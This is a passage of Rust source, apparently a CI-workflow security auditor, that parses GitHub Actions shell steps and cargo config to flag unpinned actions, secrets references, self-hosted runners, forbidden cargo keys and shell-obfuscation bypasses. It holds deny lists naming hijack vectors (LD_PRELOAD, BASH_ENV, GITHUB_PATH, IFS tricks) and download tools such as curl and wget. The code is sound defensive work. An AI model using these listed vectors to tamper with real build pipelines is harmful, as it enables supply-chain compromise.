            lower == "actions/checkout" || lower.starts_with("actions/checkout/")
        }
        _ => {
            errs.push(format!(
                "{name}:{line_no}: unpinned action `{target}` (expected 40-char lowercase SHA)"
            ));
            act_is_checkout(&target)
        }
    }
}

fn act_is_checkout(target: &str) -> bool {
    let lower = target.trim().to_ascii_lowercase();
    lower == "actions/checkout"
        || lower.starts_with("actions/checkout@")
        || lower.starts_with("actions/checkout/")
}

fn act_is_rust_cache(target: &str) -> bool {
    let lower = target.trim().to_ascii_lowercase();
    lower == "swatinem/rust-cache"
        || lower.starts_with("swatinem/rust-cache@")
        || lower.starts_with("swatinem/rust-cache/")
}

fn audit_cargo_config(path: &Path, rel: &str, errs: &mut Vec<String>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    let doc = parse_toml_doc(&text);
    for pe in &doc.parse_errors {
        errs.push(format!("{rel} TOML parse error: {pe}"));
    }
    for hdr in &doc.headers {
        let top = hdr.path.first().map(String::as_str).unwrap_or("");
        if top != "net" {
            errs.push(format!(
                "{rel}:{}: disallowed cargo config table `[{}]` (source replacement / wrapper override forbidden)",
                hdr.line,
                hdr.raw_name
            ));
        }
    }
    for ent in &doc.entries {
        let top = ent.full_path.first().map(String::as_str).unwrap_or("");
        if top != "net"
            || ent.full_path.iter().any(|s| {
                matches!(
                    s.as_str(),
                    "replace-with"
                        | "source"
                        | "patch"
                        | "replace"
                        | "registries"
                        | "rustc-wrapper"
                        | "rustc-workspace-wrapper"
                        | "rustflags"
                )
            })
        {
            errs.push(format!(
                "{rel}:{}: disallowed cargo config key `{}` (source replacement / wrapper override forbidden)",
                ent.line,
                ent.full_path.join(".")
            ));
        }
    }
}
fn is_expr_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-')
}

fn has_secrets_context_ref(clean_line: &str) -> bool {
    has_secrets_context_ref_state(clean_line, &mut false)
}

fn has_secrets_context_ref_state(text: &str, in_expr: &mut bool) -> bool {
    let lower = text.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut hit = false;
    let mut i = 0usize;
    while i + 7 <= bytes.len() {
        if &bytes[i..i + 7] == b"secrets" {
            let prev_ok = i == 0 || !is_expr_ident_char(bytes[i - 1]);
            if prev_ok {
                let mut j = i + 7;
                while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                    j += 1;
                }
                if j < bytes.len() && matches!(bytes[j], b'.' | b'[') {
                    hit = true;
                }
            }
        }
        i += 1;
    }
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' && bytes[i..].starts_with(b"${{") {
            *in_expr = true;
            i += 3;
            continue;
        }
        if *in_expr && bytes[i] == b'}' && bytes[i..].starts_with(b"}}") {
            *in_expr = false;
            i += 2;
            continue;
        }
        if *in_expr && bytes[i..].starts_with(b"secrets") {
            let prev_ok = i == 0 || !is_expr_ident_char(bytes[i - 1]);
            let after = i + 7;
            let next_ok = after >= bytes.len() || !is_expr_ident_char(bytes[after]);
            if prev_ok && next_ok {
                hit = true;
            }
        }
        i += 1;
    }
    hit
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ShellOp {
    None,
    And,
    Or,
    Semi,
    Pipe,
    Amp,
}

#[derive(Debug, Default)]
struct ShellControlState {
    block_depth: usize,
    brace_depth: usize,
    paren_depth: usize,
    pending_fn_body: bool,
    hijacked_reason: Option<String>,
    pending_operator: bool,
    continuation: bool,
    /// 백슬래시 연속줄을 결합한 논리 줄 버퍼 (셸은 백슬래시-개행을 제거한 뒤 토큰화한다).
    continuation_buf: String,
    /// 연속줄이 시작된 물리 줄 번호.
    continuation_line: usize,
    /// YAML 블록 스칼라(`run: |`)의 기준 들여쓰기 칸수 (인라인 `run:`은 `Some(0)`).
    block_content_indent: Option<usize>,
    /// `case ... esac` 블록 깊이 (패턴 종결자 `)` 뒤 명령 목록 감사용).
    case_depth: usize,
    quote: Option<char>,
    heredoc: Option<String>,
    /// 리터럴 대입으로 조립된 변수 값 (`f=GITHUB_P; f+=ATH` 같은 간접 조립 탐지용).
    var_values: BTreeMap<String, String>,
    /// 값을 정적으로 알 수 없는 변수 (명령 치환·확장·read·for 등에서 대입됨).
    tainted_vars: BTreeSet<String>,
}

fn is_env_assignment_word(w: &str) -> bool {
    let Some((name, _)) = w.split_once('=') else {
        return false;
    };
    let name = name.strip_suffix('+').unwrap_or(name);
    !name.is_empty()
        && name
            .chars()
            .next()
            .is_some_and(|c| c == '_' || c.is_ascii_alphabetic())
        && name.chars().all(|c| c == '_' || c.is_ascii_alphanumeric())
}

const SENSITIVE_GATE_ENV_VARS: [&str; 24] = [
    "PATH",
    "CARGO_HOME",
    "BASH_ENV",
    "ENV",
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "LD_AUDIT",
    "RUSTC",
    "RUSTC_WRAPPER",
    "RUSTC_WORKSPACE_WRAPPER",
    "RUSTFLAGS",
    "CARGO_BUILD_RUSTC",
    "CARGO_BUILD_RUSTC_WRAPPER",
    "RUSTUP_HOME",
    "RUSTUP_TOOLCHAIN",
    "HOME",
    "IFS",
    "CDPATH",
    "SHELLOPTS",
    "BASHOPTS",
    "GITHUB_PATH",
    "GITHUB_ENV",
    "DYLD_INSERT_LIBRARIES",
    "DYLD_LIBRARY_PATH",
];

fn is_sensitive_gate_env_var(var_name: &str) -> bool {
    let base = var_name
        .split('[')
        .next()
        .unwrap_or(var_name)
        .trim_end_matches('+')
        .trim_matches(|c: char| matches!(c, '"' | '\''));
    SENSITIVE_GATE_ENV_VARS.contains(&base)
        || base.starts_with("LD_")
        || base.starts_with("DYLD_")
        || base.starts_with("BASH_FUNC_")
        || base.starts_with("CARGO_BUILD_")
        || base.starts_with("RUSTC_")
}

fn token_mentions_sensitive_env_or_gate_bin(w: &str) -> bool {
    let clean = w.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ',' | ')' | '('));
    if is_sensitive_gate_env_var(clean) {
        return true;
    }
    let lower = clean.to_ascii_lowercase();
    lower == "klaw-gov"
        || lower.ends_with("/klaw-gov")
        || lower.contains("/.cargo/bin")
        || lower.contains("$cargo_home/bin")
        || lower.contains("${cargo_home}/bin")
}

/// 게이트 바이너리가 놓이는 경로(`~/.cargo/bin`, `$CARGO_HOME/bin`, `.../klaw-gov`) 언급 여부.
/// 명령 종류를 열거하지 않고 경로 언급 자체를 변조 시도로 본다 (curl/wget 등 비열거 명령 포함).
fn token_mentions_gate_bin_path(w: &str) -> bool {
    let clean = w.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ',' | ')' | '('));
    let lower = clean.to_ascii_lowercase();
    lower.ends_with("/klaw-gov")
        || lower.ends_with("\\klaw-gov")
        || lower.contains("/.cargo/bin")
        || lower.contains("\\.cargo\\bin")
        || lower.contains("$cargo_home/bin")
        || lower.contains("${cargo_home}/bin")
        || lower.contains("$cargo_home\\bin")
        || lower.contains("${cargo_home}\\bin")
}

/// 리터럴 조립값이 스텝 간 지속되는 민감 대상(GITHUB_PATH/GITHUB_ENV 파일, 게이트 바이너리 경로)을 가리키는지.
fn assembled_value_is_sensitive_target(value: &str) -> bool {
    let upper = value.to_ascii_uppercase();
    upper.contains("GITHUB_PATH")
        || upper.contains("GITHUB_ENV")
        || token_mentions_gate_bin_path(value)
}

/// `${IFS}`/`$IFS` 단어 분리를 실제 공백으로 정규화한다 (`cd${IFS}/tmp` 우회 차단).
fn normalize_ifs_separators(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let bytes = line.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if line[i..].starts_with("${IFS") {
            if let Some(end) = line[i..].find('}') {
                out.push(' ');
                i += end + 1;
                continue;
            }
        }
        if line[i..].starts_with("$IFS")
            && line[i + 4..]
                .chars()
                .next()
                .is_none_or(|c| !(c == '_' || c.is_ascii_alphanumeric()))
        {
            out.push(' ');
            i += 4;
            continue;
        }
        let ch_len = line[i..].chars().next().map_or(1, |c| c.len_utf8());
        out.push_str(&line[i..i + ch_len]);
        i += ch_len;
    }
    out
}

/// 알려진 리터럴 변수들의 다중 보간(`$a$b`, `${a}PATH` 등)을 정적으로 전개한다.
fn expand_known_var_refs(value: &str, known_vars: &BTreeMap<String, String>) -> Option<String> {
    if value.contains('`') || value.contains("$(") || value.contains("${{") {
        return None;
    }
    let mut out = String::with_capacity(value.len());
    let bytes = value.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' {
            if bytes.get(i + 1) == Some(&b'{') {
                let end = value[i + 2..].find('}')? + i + 2;
                let vname = &value[i + 2..end];
                if vname.is_empty() || !vname.chars().all(|c| c == '_' || c.is_ascii_alphanumeric())
                {
                    return None;
                }
                out.push_str(known_vars.get(vname)?);
                i = end + 1;
            } else {
                let mut j = i + 1;
                while j < bytes.len() && (bytes[j] == b'_' || bytes[j].is_ascii_alphanumeric()) {
                    j += 1;
                }
                if j == i + 1 {
                    return None;
                }
                let vname = &value[i + 1..j];
                out.push_str(known_vars.get(vname)?);
                i = j;
            }
        } else {
            let ch = value[i..].chars().next()?;
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    Some(out)
}

/// `command -p`·`builtin --`·`env`·`nice`·`nohup`·`time`·`stdbuf`·`timeout` 등 투명 실행 래퍼를 벗겨
/// 실제 실행되는 명령어와 꼬리 인자를 돌려준다 (`command -v`/`-V` 경로 조회는 실행 래퍼가 아니므로 제외).
fn unwrap_exec_command_words(words: &[String]) -> Option<(&str, &str, &[String])> {
    let mut i = 0usize;
    while i < words.len() {
        let w = words[i].as_str();
        if is_env_assignment_word(w) {
            i += 1;
            continue;
        }
        let base = w.rsplit('/').next().unwrap_or(w);
        match base {
            "builtin" => {
                i += 1;
                if i < words.len() && words[i] == "--" {
                    i += 1;
                }
            }
            "command" => {
                let mut j = i + 1;
                let mut lookup_only = false;
                while j < words.len() && words[j].starts_with('-') {
                    let flag = words[j].as_str();
                    if flag == "--" {
                        j += 1;
                        break;
                    }
                    if flag[1..].chars().any(|c| c == 'v' || c == 'V') {
                        lookup_only = true;
                        break;
                    }
                    j += 1;
                }
                if lookup_only {
                    break;
                }
                i = j;
            }
            "env" => {
                i += 1;
                while i < words.len() {
                    let arg = words[i].as_str();
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(
                        arg,
                        "-u" | "-C" | "-S" | "--unset" | "--chdir" | "--split-string"
                    ) {
                        i = (i + 2).min(words.len());
                        continue;
                    }
                    if arg.starts_with('-') || arg.contains('=') {
                        i += 1;
                        continue;
                    }
                    break;
                }
            }
            "nice" | "nohup" | "time" | "stdbuf" | "setsid" => {
                i += 1;
                while i < words.len() {
                    let arg = words[i].as_str();
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if base == "nice" && arg == "-n" {
                        i = (i + 2).min(words.len());
                        continue;
                    }
                    if arg.starts_with('-') {
                        i += 1;
                        continue;
                    }
                    break;
                }
            }
            "timeout" => {
                i += 1;
                while i < words.len() {
                    let arg = words[i].as_str();
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(arg, "-k" | "-s" | "--kill-after" | "--signal") {
                        i = (i + 2).min(words.len());
                        continue;
                    }
                    if arg.starts_with('-') {
                        i += 1;
                        continue;
                    }
                    break;
                }
                if i < words.len() {
                    i += 1;
                }
            }
            _ => break,
        }
    }
    let bcmd = words.get(i).map(String::as_str)?;
    let bcmd_base = bcmd.rsplit('/').next().unwrap_or(bcmd);
    Some((bcmd, bcmd_base, &words[i + 1..]))
}

/// 토큰 안의 `$VAR`/`${VAR...}`/`${!VAR}` 참조 변수 이름들을 수집한다.
fn var_refs_in_token(token: &str) -> Vec<String> {
    let mut refs = Vec::new();
    let bytes = token.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' {
            let mut j = i + 1;
            if j < bytes.len() && bytes[j] == b'{' {
                j += 1;
                if j < bytes.len() && bytes[j] == b'!' {
                    j += 1;
                }
            }
            let start = j;
            while j < bytes.len() && (bytes[j] == b'_' || bytes[j].is_ascii_alphanumeric()) {
                j += 1;
            }
            if j > start && (bytes[start] == b'_' || bytes[start].is_ascii_alphabetic()) {
                refs.push(token[start..j].to_string());
            }
            i = j.max(i + 1);
        } else {
            i += 1;
        }
    }
    refs
}

fn is_write_command(base: &str) -> bool {
    matches!(
        base,
        "cp" | "mv"
            | "ln"
            | "install"
            | "rm"
            | "unlink"
            | "dd"
            | "tee"
            | "truncate"
            | "curl"
            | "wget"
            | "chmod"
            | "chown"
            | "touch"
            | "rsync"
            | "scp"
            | "tar"
            | "unzip"
            | "sed"
            | "awk"
            | "gawk"
            | "mawk"
    )
}

fn is_allowed_github_hosted_runner_label(raw_label: &str) -> bool {
    let l = unquote_yaml_scalar(raw_label).trim().to_ascii_lowercase();
    if l.is_empty() || l.contains("${{") || l.contains("self-hosted") {
        return false;
    }
    matches!(
        l.as_str(),
        "ubuntu-latest"
            | "ubuntu-24.04"
            | "ubuntu-22.04"
            | "ubuntu-20.04"
            | "ubuntu-slim"
            | "ubuntu-24.04-arm"
            | "ubuntu-22.04-arm"
            | "macos-latest"
            | "macos-15"
            | "macos-15-intel"
            | "macos-14"
            | "macos-13"
            | "windows-latest"
            | "windows-2025"
            | "windows-2022"
            | "windows-11-arm"
    )
}

fn runs_on_value_has_non_github_hosted_runner(raw_val: &str) -> bool {
    let v = strip_yaml_node_props(raw_val.trim()).trim();
    if v.is_empty() {
        return true;
    }
    let decoded = decode_yaml_double_quoted_line(v);
    if decoded.contains("${{") || decoded.to_ascii_lowercase().contains("self-hosted") {
        return true;
    }
    if v.starts_with('[') {
        if !v.ends_with(']') {
            return true;
        }
        let items = split_flow_items(&v[1..v.len() - 1]);
        return items.is_empty()
            || items
                .into_iter()
                .any(|item| !is_allowed_github_hosted_runner_label(item));
    }
    if v.starts_with('{') || is_yaml_block_scalar_header(v) {
        return true;
    }
    !is_allowed_github_hosted_runner_label(&decoded)
}

fn is_allowed_ci_shell_spec(raw_val: &str) -> bool {
    let s = unquote_yaml_scalar(raw_val);
    let st = s.trim();
    matches!(
        st,
        "bash"
            | "sh"
            | "bash -e {0}"
            | "bash -eo pipefail {0}"
            | "bash --noprofile --norc -eo pipefail {0}"
            | "/bin/bash -e {0}"
            | "/bin/bash -eo pipefail {0}"
            | "/usr/bin/bash -e {0}"
            | "/usr/bin/bash -eo pipefail {0}"
    )
}

fn is_repo_root_working_dir(raw_val: &str) -> bool {
    let wd = unquote_yaml_scalar(raw_val);
    matches!(
        wd.trim(),
        "." | "./" | "${{ github.workspace }}" | "${{github.workspace}}"
    )
}

fn is_shell_control_word(w: &str) -> bool {
    matches!(
        w,
        "if" | "then"
            | "else"
            | "elif"
            | "fi"
            | "for"
            | "while"
            | "until"
            | "do"
            | "done"
            | "case"
            | "esac"
            | "in"
            | "select"
            | "function"
            | "!"
            | "{"
            | "}"
            | "("
            | ")"
    )
}

fn advance_shell_quote_state(line: &str, quote: &mut Option<char>) {
    let mut chars = line.chars();
    while let Some(ch) = chars.next() {
        match *quote {
            Some(q) => {
                if q == '"' && ch == '\\' {
                    let _ = chars.next();
                } else if ch == q {
                    *quote = None;
                }
            }
            None => {
                if ch == '"' || ch == '\'' {
                    *quote = Some(ch);
                }
            }
        }
    }
}

fn ends_with_odd_backslashes(s: &str) -> bool {
    s.chars().rev().take_while(|c| *c == '\\').count() % 2 == 1
}

fn matching_close_paren(words: &[String], open_idx: usize) -> Option<usize> {
    let mut d = 0usize;
    for (j, tok) in words.iter().enumerate().skip(open_idx) {
        if tok == "(" {
            d += 1;
        } else if tok == ")" {
            d = d.saturating_sub(1);
            if d == 0 {
                return Some(j);
            }
        }
    }
    None
}

/// 셸 물리 줄(또는 결합 중인 논리 줄)에서 따옴표 밖 `#` 주석을 분리하고,
/// 주석 없이 이스케이프되지 않은 후행 `\`로 끝나는지(`continues`) 판정한다.
/// - 셸에서 `#` 주석은 줄 첫머리·공백·연산자(`;`, `&`, `|`, `(`, `)`) 직후에만 시작하며,
///   주석 안의 후행 `\`는 다음 줄로 이어지지 않는다.
/// - 작은따옴표(`'...'`) 안의 후행 `\`는 백슬래시-개행 제거 대상이 아니다.
fn split_shell_comment_and_continuation(line: &str) -> (&str, bool) {
    let s = line.trim_end_matches('\r');
    let mut quote: Option<char> = None;
    let mut prev_starts_word = true;
    let mut chars = s.char_indices().peekable();
    while let Some((i, ch)) = chars.next() {
        match quote {
            Some('\'') => {
                if ch == '\'' {
                    quote = None;
                }
            }
            Some('"') => {
                if ch == '\\' {
                    if chars.peek().is_none() {
                        return (&s[..i], true);
                    }
                    let _ = chars.next();
                } else if ch == '"' {
                    quote = None;
                }
            }
            Some(_) => {}
            None => match ch {
                '\'' | '"' => {
                    quote = Some(ch);
                    prev_starts_word = false;
                }
                '\\' => {
                    if chars.peek().is_none() {
                        return (&s[..i], true);
                    }
                    let _ = chars.next();
                    prev_starts_word = false;
                }
                '#' if prev_starts_word => {
                    return (&s[..i], false);
                }
                c => {
                    prev_starts_word =
                        c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(' | ')');
                }
            },
        }
    }
    (s, false)
}

fn is_redir_fd_prefix_before_angle(s: &str) -> bool {
    let Some(last) = s.chars().last() else {
        return false;
    };
    if !matches!(last, '<' | '>') {
        return false;
    }
    let prefix = &s[..s.len() - last.len_utf8()];
    if prefix.is_empty() || (prefix == "&" && last == '>') {
        return true;
    }
    if prefix.bytes().all(|b| b.is_ascii_digit()) {
        return true;
    }
    if let Some(ident) = prefix.strip_prefix('{').and_then(|r| r.strip_suffix('}')) {
        let mut chars = ident.chars();
        return chars
            .next()
            .is_some_and(|c| c == '_' || c.is_ascii_alphabetic())
            && chars.all(|c| c == '_' || c.is_ascii_alphanumeric());
    }
    false
}

/// 토큰이 셸 리다이렉션이면 `Some(needs_target_token)`을 돌려준다.
/// - `Some(true)`: 대상 토큰이 뒤에 따로 오는 단독 연산자(`>`, `2>`, `<`, `&>`, `<<<` 등)
/// - `Some(false)`: 대상/FD가 같은 토큰에 붙은 리다이렉션(`>/dev/null`, `2>/dev/null`, `2>&1`, `&>/dev/null` 등)
fn parse_redirection_prefix(tok: &str) -> Option<bool> {
    if let Some(rest) = tok.strip_prefix("&>>") {
        return Some(rest.is_empty());
    }
    if let Some(rest) = tok.strip_prefix("&>") {
        return Some(rest.is_empty());
    }
    let prefix_len = if tok.starts_with('<') || tok.starts_with('>') {
        0
    } else if tok.starts_with('{') {
        let close_brace = tok.find('}')?;
        let ident = &tok[1..close_brace];
        let mut chars = ident.chars();
        if !chars
            .next()
            .is_some_and(|c| c == '_' || c.is_ascii_alphabetic())
            || !chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
        {
            return None;
        }
        if !matches!(tok.as_bytes().get(close_brace + 1), Some(b'<' | b'>')) {
            return None;
        }
        close_brace + 1
    } else {
        let digits = tok.bytes().take_while(|b| b.is_ascii_digit()).count();
        if digits == 0 || !matches!(tok.as_bytes().get(digits), Some(b'<' | b'>')) {
            return None;
        }
        digits
    };
    let rest = &tok[prefix_len..];
    for op in ["<<-", "<<<", ">>", "<<", "<>", ">|", ">&", "<&", ">", "<"] {
        if let Some(after_op) = rest.strip_prefix(op) {
            return Some(after_op.is_empty());
        }
    }
    None
}

/// `words[idx..]`가 셸 리다이렉션(파일·FD·히어스트링·프로세스 치환 `> >(...)` / `< <(...)`)으로
/// 시작하면 해당 리다이렉션을 건너뛴 다음 인덱스를 돌려준다.
fn consume_leading_shell_redirection(words: &[String], idx: usize) -> Option<usize> {
    let needs_target = parse_redirection_prefix(words.get(idx)?.as_str())?;
    if !needs_target {
        return Some(idx + 1);
    }
    if matches!(words.get(idx + 1).map(String::as_str), Some(">" | "<"))
        && words.get(idx + 2).map(String::as_str) == Some("(")
    {
        return matching_close_paren(words, idx + 2).map(|close| close + 1);
    }
    if words.get(idx + 1).is_some_and(|t| t != "(" && t != ")") {
        return Some(idx + 2);
    }
    None
}

fn skip_leading_shell_redirections(words: &[String], mut idx: usize) -> usize {
    while idx < words.len() {
        let Some(next) = consume_leading_shell_redirection(words, idx) else {
            break;
        };
        idx = next;
    }
    idx
}

/// 단순 명령 토큰열에서 모든 위치의 리다이렉션을 분리해 실제 실행 `argv`와
/// 프로세스 치환(`>(...)` / `<(...)`) 내부 명령 목록, 리다이렉션 존재 여부를 돌려준다.
fn extract_argv_and_proc_substs(words: &[String]) -> (Vec<String>, Vec<Vec<String>>, bool) {
    let mut argv = Vec::new();
    let mut proc_cmds = Vec::new();
    let mut had_redirection = false;
    let mut queue: Vec<&[String]> = Vec::new();
    let mut k = 0usize;
    while k < words.len() {
        if let Some(next_k) = consume_leading_shell_redirection(words, k) {
            had_redirection = true;
            if next_k >= k + 4
                && matches!(words.get(k + 1).map(String::as_str), Some(">" | "<"))
                && words.get(k + 2).map(String::as_str) == Some("(")
                && words.get(next_k - 1).map(String::as_str) == Some(")")
            {
                queue.push(&words[k + 3..next_k - 1]);
            }
            k = next_k;
            continue;
        }
        if matches!(words[k].as_str(), ">" | "<")
            && words.get(k + 1).map(String::as_str) == Some("(")
        {
            if let Some(close) = matching_close_paren(words, k + 1) {
                if close > k + 2 {
                    queue.push(&words[k + 2..close]);
                }
                argv.push(format!("{}()", words[k]));
                k = close + 1;
                continue;
            }
        }
        argv.push(words[k].clone());
        k += 1;
    }
    while let Some(inner) = queue.pop() {
        let (inner_argv, inner_procs, _) = extract_argv_and_proc_substs(inner);
        if !inner_argv.is_empty() {
            proc_cmds.push(inner_argv);
        }
        proc_cmds.extend(inner_procs);
    }
    (argv, proc_cmds, had_redirection)
}

/// `case` 패턴 종결자 `)` 토큰 위치를 찾는다. `$(...)`·서브셸·함수 정의의 괄호는
/// 중첩 깊이로 건너뛰고, 패턴 접두 `(pat)`의 여는 괄호는 중첩이 아닌 선택적 접두로 본다.
/// 닫는 `)` 뒤에 리다이렉션만 오는 경우(`(subshell) >/dev/null`, `(subshell) > >(cat)`)는
/// 서브셸 후행 리다이렉션으로 유지하고, 리다이렉션 뒤에 본문 명령 토큰이 이어지는 경우
/// (`(x) >/dev/null set +e`, `(x) > >(cat) set +e`)만 패턴 접두 `(pat)`로 판정한다.
fn find_case_pattern_terminator(words: &[String]) -> Option<usize> {
    let mut depth = 0usize;
    let mut saw_in_at_zero = false;
    let mut saw_leading_pattern_open = false;
    let mut top_words_since_start = 0usize;
    let last = words.len().saturating_sub(1);
    for (i, w) in words.iter().enumerate() {
        if w == "(" {
            let prev_is_in = i > 0 && words[i - 1] == "in" && depth == 0;
            let leading_case_paren = i == 0
                && matching_close_paren(words, 0).is_some_and(|close| {
                    skip_leading_shell_redirections(words, close + 1) < words.len()
                });
            if (prev_is_in && last > i) || leading_case_paren {
                if leading_case_paren {
                    saw_leading_pattern_open = true;
                }
                continue;
            }
            depth += 1;
        } else if w == ")" {
            if depth == 0 {
                if saw_in_at_zero || saw_leading_pattern_open || top_words_since_start <= 1 {
                    return Some(i);
                }
                return None;
            }
            depth -= 1;
        } else if depth == 0 {
            if w == "in" {
                saw_in_at_zero = true;
            }
            top_words_since_start += 1;
        }
    }
    None
}

fn split_shell_commands(clean_line: &str) -> Result<Vec<(Vec<String>, ShellOp)>, String> {
    let trimmed = clean_line.trim();
    if trimmed.is_empty() {
        return Ok(Vec::new());
    }
    if ends_with_odd_backslashes(trimmed) {
        return Err("backslash line continuation in shell command is not allowed".into());
    }
    let mut cmds: Vec<(Vec<String>, ShellOp)> = Vec::new();
    let mut cur_toks: Vec<String> = Vec::new();
    let mut cur_tok = String::new();
    let mut in_tok = false;
    let mut quote: Option<char> = None;
    let mut chars = trimmed.chars().peekable();
    while let Some(ch) = chars.next() {
        if let Some(q) = quote {
            if q == '"' && ch == '\\' {
                if let Some(nxt) = chars.next() {
                    cur_tok.push(nxt);
                }
            } else if ch == q {
                quote = None;
            } else {
                cur_tok.push(ch);
            }
            continue;
        }
        match ch {
            '"' | '\'' => {
                quote = Some(ch);
                in_tok = true;
            }
            '\\' => {
                if let Some(nxt) = chars.next() {
                    cur_tok.push(nxt);
                    in_tok = true;
                }
            }
            c if c.is_whitespace() => {
                if in_tok {
                    cur_toks.push(std::mem::take(&mut cur_tok));
                    in_tok = false;
                }
            }
            ';' => {
                if in_tok {
                    cur_toks.push(std::mem::take(&mut cur_tok));
                    in_tok = false;
                }
                if !cur_toks.is_empty() {
                    cmds.push((std::mem::take(&mut cur_toks), ShellOp::Semi));
                }
            }
            '&' => {
                if chars.peek() != Some(&'&') {
                    if in_tok && is_redir_fd_prefix_before_angle(&cur_tok) {
                        cur_tok.push('&');
                        continue;
                    }
                    if !in_tok && chars.peek() == Some(&'>') {
                        cur_tok.push('&');
                        in_tok = true;
                        continue;
                    }
                }
                let op = if chars.peek() == Some(&'&') {
                    let _ = chars.next();
                    ShellOp::And
                } else {
                    ShellOp::Amp
                };
                if in_tok {
                    cur_toks.push(std::mem::take(&mut cur_tok));
                    in_tok = false;
                }
                if !cur_toks.is_empty() {
                    cmds.push((std::mem::take(&mut cur_toks), op));
                }
            }
            '|' => {
                if chars.peek() != Some(&'|')
                    && in_tok
                    && cur_tok.ends_with('>')
                    && is_redir_fd_prefix_before_angle(&cur_tok)
                {
                    cur_tok.push('|');
                    continue;
                }
                let op = if chars.peek() == Some(&'|') {
                    let _ = chars.next();
                    ShellOp::Or
                } else {
                    ShellOp::Pipe
                };
                if in_tok {
                    cur_toks.push(std::mem::take(&mut cur_tok));
                    in_tok = false;
                }
                if !cur_toks.is_empty() {
                    cmds.push((std::mem::take(&mut cur_toks), op));
                }
            }
            '(' | ')' => {
                if in_tok {
                    cur_toks.push(std::mem::take(&mut cur_tok));
                    in_tok = false;
                }
                cur_toks.push(ch.to_string());
            }
            '{' if !in_tok
                && chars.peek().is_none_or(|nxt| {
                    nxt.is_whitespace() || matches!(nxt, ';' | '&' | '|' | ')')
                }) =>
            {
                if !cur_toks.is_empty() {
                    cmds.push((std::mem::take(&mut cur_toks), ShellOp::None));
                }
                cmds.push((vec!["{".to_string()], ShellOp::None));
            }
            '}' if !in_tok
                && chars.peek().is_none_or(|nxt| {
                    nxt.is_whitespace() || matches!(nxt, ';' | '&' | '|' | ')' | '}')
                }) =>
            {
                if !cur_toks.is_empty() {
                    cmds.push((std::mem::take(&mut cur_toks), ShellOp::None));
                }
                cmds.push((vec!["}".to_string()], ShellOp::None));
            }
            other => {
                cur_tok.push(other);
                in_tok = true;
            }
        }
    }
    if quote.is_some() {
        return Err("unclosed quote in workflow shell command".into());
    }
    if in_tok {
        cur_toks.push(cur_tok);
    }
    if !cur_toks.is_empty() {
        cmds.push((cur_toks, ShellOp::None));
    }
    Ok(cmds)
}

fn is_valid_shell_fn_name(s: &str) -> bool {
    !s.is_empty()
        && !is_shell_control_word(s)
        && !is_env_assignment_word(s)
        && !s
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, '(' | ')' | '{' | '}' | ';' | '&' | '|'))
}

fn strip_shell_fn_header(words: &[String]) -> (Option<&str>, &[String]) {
    if words.first().map(String::as_str) == Some("function") {
        if let Some(name) = words.get(1).map(String::as_str) {
            if is_valid_shell_fn_name(name) {
                if words.get(2).map(String::as_str) == Some("(")
                    && words.get(3).map(String::as_str) == Some(")")
                {
                    return (Some(name), &words[4..]);
                }
                return (Some(name), &words[2..]);
            }
        }
    }
    if words.len() >= 3 && words[1] == "(" && words[2] == ")" && is_valid_shell_fn_name(&words[0]) {
        return (Some(words[0].as_str()), &words[3..]);
    }
    (None, words)
}

/// `set` 내장 명령의 인자가 errexit(`-e`/`-o errexit`)를 끄는지 판정한다.
/// `set +e`, `set +eo pipefail`, `set +euo pipefail`, `set +ex`, `set +e +u`,
/// `set +o errexit`, `set -o +errexit`, `set -o errexit +o errexit` 같은 결합·분리 형식을
/// 모두 처리한다. `--`/`-`/`+` 이후는 옵션 종료(위치 인자)이므로 무시한다.
fn set_disables_errexit(args: &[String]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let a = args[i].as_str();
        if matches!(a, "--" | "-" | "+") {
            break;
        }
        let (disable_sign, flags) = if let Some(rest) = a.strip_prefix('+') {
            (true, rest)
        } else if let Some(rest) = a.strip_prefix('-') {
            (false, rest)
        } else {
            // 옵션 문자가 아닌 인자(위치 인자 등)는 errexit 상태를 바꾸지 않는다.
            i += 1;
            continue;
        };
        let bytes = flags.as_bytes();
        let mut j = 0usize;
        while j < bytes.len() {
            let c = bytes[j] as char;
            if c == 'e' && disable_sign {
                return true;
            }
            if c == 'o' {
                // `-o`/`+o` 뒤의 옵션 이름은 같은 토큰 나머지이거나 다음 인자다.
                if j + 1 < bytes.len() {
                    let rem = &flags[j + 1..];
                    let (opt_disable, opt_name) = if let Some(r) = rem.strip_prefix('+') {
                        (true, r)
                    } else if let Some(r) = rem.strip_prefix('-') {
                        (false, r)
                    } else {
                        (disable_sign, rem)
                    };
                    if opt_name == "errexit" && opt_disable {
                        return true;
                    }
                    // 옵션 이름이 아니면 나머지 문자를 플래그로 계속 해석한다(`+oe` 등).
                    j += 1;
                    continue;
                }
                if let Some(next) = args.get(i + 1) {
                    i += 1;
                    let (opt_disable, opt_name) = if let Some(r) = next.strip_prefix('+') {
                        (true, r)
                    } else if let Some(r) = next.strip_prefix('-') {
                        (false, r)
                    } else {
                        (disable_sign, next.as_str())
                    };
                    if opt_name == "errexit" && opt_disable {
                        return true;
                    }
                }
                break;
            }
            j += 1;
        }
        i += 1;
    }
    false
}

/// `run:` 블록이 끝났는데 백슬래시 연속줄이 완결되지 않은 경우 fail-closed로 거부한다
/// (셸은 파일 끝의 백슬래시-개행도 제거하고 마지막 명령을 실행한다).
fn flush_unterminated_run_continuation(
    name: &str,
    ctl: &mut ShellControlState,
    errs: &mut Vec<String>,
